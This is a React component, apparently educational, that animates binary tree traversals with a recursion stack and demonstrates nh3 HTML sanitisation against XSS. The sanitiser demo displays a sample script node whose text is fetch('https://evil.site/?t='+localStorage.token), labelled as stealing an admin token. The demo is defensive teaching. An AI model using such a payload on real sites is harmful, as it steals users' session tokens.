import React, { useMemo, useState } from 'react';
import { RotateCcw, ShieldAlert, StepForward } from 'lucide-react';

interface BtNode {
  id: string;
  x: number;
  y: number;
  left?: string;
  right?: string;
}

const BT_NODES: Record<string, BtNode> = {
  A: { id: 'A', x: 180, y: 36, left: 'B', right: 'C' },
  B: { id: 'B', x: 96, y: 102, left: 'D', right: 'E' },
  C: { id: 'C', x: 264, y: 102, left: 'F' },
  D: { id: 'D', x: 52, y: 170 },
  E: { id: 'E', x: 140, y: 170 },
  F: { id: 'F', x: 220, y: 170 },
};

interface StepState {
  active: string;
  visited: string[];
  stackOrQueue: string[];
  note: string;
}

function buildTraversal(order: 'pre' | 'in' | 'post' | 'level'): StepState[] {
  const steps: StepState[] = [];
  const visited: string[] = [];

  if (order === 'level') {
    const q = ['A'];
    while (q.length) {
      const u = q.shift()!;
      visited.push(u);
      const n = BT_NODES[u];
      if (n.left) q.push(n.left);
      if (n.right) q.push(n.right);
      steps.push({
        active: u,
        visited: [...visited],
        stackOrQueue: [...q],
        note: `层序出队访问 ${u}，将其左右孩子加入队列尾部`,
      });
    }
    return steps;
  }

  const callStack: string[] = [];
  const dfs = (id?: string) => {
    if (!id) return;
    callStack.push(`${order.toUpperCase()}(${id})`);
    const n = BT_NODES[id];
    if (order === 'pre') {
      visited.push(id);
      steps.push({ active: id, visited: [...visited], stackOrQueue: [...callStack], note: `先序访问根 ${id}（调用栈深 ${callStack.length}）` });
    }
    dfs(n.left);
    if (order === 'in') {
      visited.push(id);
      steps.push({ active: id, visited: [...visited], stackOrQueue: [...callStack], note: `左子树已返回 → 中序访问 ${id}（栈深 ${callStack.length}）` });
    }
    dfs(n.right);
    if (order === 'post') {
      visited.push(id);
      steps.push({ active: id, visited: [...visited], stackOrQueue: [...callStack], note: `左右子树全返回 → 后序访问 ${id}（栈深 ${callStack.length}）` });
    }
    callStack.pop();
  };
  dfs('A');
  return steps;
}

export const Ch5TreeRecursionViz: React.FC = () => {
  const [tab, setTab] = useState<'bt' | 'dom'>('bt');
  const [order, setOrder] = useState<'pre' | 'in' | 'post' | 'level'>('in');
  const [step, setStep] = useState(0);
  const [pruned, setPruned] = useState(false);

  const trace = useMemo(() => buildTraversal(order), [order]);
  const cur = trace[Math.min(step, trace.length - 1)];

  return (
    <div className="space-y-3">
      <div className="flex flex-wrap gap-1.5">
        <button type="button" onClick={() => setTab('bt')} className={`text-xs px-3 py-1.5 rounded-lg cursor-pointer ${tab === 'bt' ? 'btn-primary' : 'btn-ghost'}`}>
          ① 二叉树 4 种遍历 + 递归调用栈帧
        </button>
        <button type="button" onClick={() => setTab('dom')} className={`text-xs px-3 py-1.5 rounded-lg cursor-pointer ${tab === 'dom' ? 'btn-primary' : 'btn-ghost'}`}>
          ② D.I.O nh3 DOM 多叉树先序净化防 XSS
        </button>
      </div>

      {tab === 'bt' ? (
        <div className="p-3.5 rounded-xl bg-[var(--surface-sunken)] border border-[var(--divider)] space-y-3">
          <div className="flex flex-wrap items-center justify-between gap-2">
            <div className="flex gap-1">
              {([
                ['pre', '先序 (根左右)'],
                ['in', '中序 (左根右)'],
                ['post', '后序 (左右根)'],
                ['level', '层序 (队列)'],
              ] as const).map(([k, label]) => (
                <button
                  key={k}
                  type="button"
                  onClick={() => {
                    setOrder(k);
                    setStep(0);
                  }}
                  className={`text-[11px] px-2.5 py-1 rounded-lg cursor-pointer ${order === k ? 'btn-primary' : 'btn-ghost'}`}
                >
                  {label}
                </button>
              ))}
            </div>
            <div className="flex gap-1.5">
              <button
                type="button"
                disabled={step >= trace.length - 1}
                onClick={() => setStep((s) => Math.min(trace.length - 1, s + 1))}
                className="btn-primary text-xs px-2.5 py-1 inline-flex items-center gap-1"
              >
                <StepForward className="w-3.5 h-3.5" /> 下一步 ({step + 1}/{trace.length})
              </button>
              <button type="button" onClick={() => setStep(0)} className="btn-ghost text-xs px-2 py-1 inline-flex items-center gap-1">
                <RotateCcw className="w-3.5 h-3.5" /> 重置
              </button>
            </div>
          </div>

          <div className="grid md:grid-cols-[1fr_210px] gap-3">
            <div className="rounded-xl bg-[var(--surface)] border border-[var(--divider)] p-2 flex items-center justify-center">
              <svg viewBox="0 0 360 205" className="w-full max-w-[360px] h-auto">
                {Object.values(BT_NODES).map((n) => (
                  <React.Fragment key={`e-${n.id}`}>
                    {n.left && (
                      <line
                        x1={n.x}
                        y1={n.y}
                        x2={BT_NODES[n.left].x}
                        y2={BT_NODES[n.left].y}
                        stroke="var(--control-border)"
                        strokeWidth="2"
                      />
                    )}
                    {n.right && (
                      <line
                        x1={n.x}
                        y1={n.y}
                        x2={BT_NODES[n.right].x}
                        y2={BT_NODES[n.right].y}
                        stroke="var(--control-border)"
                        strokeWidth="2"
                      />
                    )}
                  </React.Fragment>
                ))}
                {Object.values(BT_NODES).map((n) => {
                  const isActive = cur.active === n.id;
                  const isVis = cur.visited.includes(n.id);
                  return (
                    <g key={n.id}>
                      <circle
                        cx={n.x}
                        cy={n.y}
                        r={19}
                        fill={isActive ? 'var(--action)' : isVis ? 'var(--dio-mint-tint)' : 'var(--surface-sunken)'}
                        stroke={isActive ? 'var(--action)' : isVis ? 'var(--dio-mint)' : 'var(--control-border)'}
                        strokeWidth={isActive ? 3 : 2}
                      />
                      <text
                        x={n.x}
                        y={n.y + 5}
                        textAnchor="middle"
                        fontSize="13"
                        fontWeight="700"
                        fill={isActive ? '#FFFFFF' : 'var(--text)'}
                      >
                        {n.id}
                      </text>
                    </g>
                  );
                })}
              </svg>
            </div>

            <div className="rounded-xl bg-[var(--surface)] border border-[var(--divider)] p-3 flex flex-col justify-between">
              <div>
                <div className="text-[11px] font-bold text-[var(--action)] mb-2">
                  {order === 'level' ? '辅助队列 (FIFO)' : '系统递归调用栈 (LIFO)'}
                </div>
                <div className="flex flex-col-reverse gap-1.5 min-h-[110px]">
                  {cur.stackOrQueue.length === 0 ? (
                    <span className="text-xs text-[var(--text-muted)]">空</span>
                  ) : (
                    cur.stackOrQueue.map((frame, i) => (
                      <div
                        key={i}
                        className={`mono text-xs px-2.5 py-1 rounded border text-center ${
                          i === cur.stackOrQueue.length - 1
                            ? 'bg-[var(--action-subtle)] border-[var(--action)] text-[var(--action)] font-bold'
                            : 'bg-[var(--surface-sunken)] border-[var(--divider)] text-[var(--text-secondary)]'
                        }`}
                      >
                        {frame}
                      </div>
                    ))
                  )}
                </div>
              </div>
              <div className="pt-2 border-t border-[var(--divider)] text-xs">
                <div className="text-[10px] text-[var(--text-muted)]">已输出序列：</div>
                <div className="mono font-bold text-[var(--success)] tracking-wider mt-0.5">
                  {cur.visited.join(' → ')}
                </div>
              </div>
            </div>
          </div>

          <div className="text-xs text-[var(--text-secondary)] bg-[var(--surface)] px-3 py-2 rounded-lg border border-[var(--divider)]">
            {cur.note}
          </div>
        </div>
      ) : (
        <div className="p-3.5 rounded-xl bg-[var(--surface-sunken)] border border-[var(--divider)] space-y-3">
          <div className="flex flex-wrap items-center justify-between gap-2">
            <div className="text-xs">
              <strong className="text-[var(--text)]">D.I.O `sanitize_blog_html()` (catalog.py L175-L187)</strong>
              <span className="block text-[11px] text-[var(--text-muted)]">
                nh3 先将 HTML 解析成多叉 DOM 树，再先序遍历白名单整枝裁剪恶意子树！
              </span>
            </div>
            <button
              type="button"
              onClick={() => setPruned((p) => !p)}
              className="btn-primary text-xs px-3 py-1.5 inline-flex items-center gap-1"
            >
              <ShieldAlert className="w-3.5 h-3.5" /> {pruned ? '还原含攻击原文' : '运行 nh3 先序子树裁剪'}
            </button>
          </div>

          <div className="p-3 rounded-xl bg-[var(--surface)] border border-[var(--divider)] mono text-xs space-y-2">
            <div className="px-2.5 py-1 rounded bg-[var(--action-subtle)] text-[var(--action)] font-bold inline-block">
              &lt;article&gt;（根结点 · 白名单允许）
            </div>
            <div className="pl-6 border-l-2 border-[var(--divider)] space-y-2">
              <div className="px-2.5 py-1 rounded bg-[var(--success-bg)] text-[var(--success)] inline-block">
                ├── &lt;h2&gt; "ADHD 注意力原理"（保留）
              </div>
              <div className="block">
                <div className="px-2.5 py-1 rounded bg-[var(--success-bg)] text-[var(--success)] inline-block">
                  ├── &lt;p&gt; "多巴胺调节执行功能"（保留）
                </div>
              </div>
              <div
                className={`p-2 rounded-lg border transition-all ${
                  pruned
                    ? 'bg-[var(--error-bg)]/40 border-dashed border-[var(--error)]/40 line-through opacity-45'
                    : 'bg-[var(--error-bg)] border-[var(--error)] text-[var(--error)]'
                }`}
              >
                <div className="font-bold">
                  └── &lt;script&gt;（黑名单危险节点！{pruned ? '→ 已整棵子树剪除 ✓' : '→ 企图窃取管理员 Token'}）
                </div>
                <div className="pl-5 text-[11px] mt-1">
                  └── TextNode: "fetch('https://evil.site/?t='+localStorage.token)"
                </div>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};
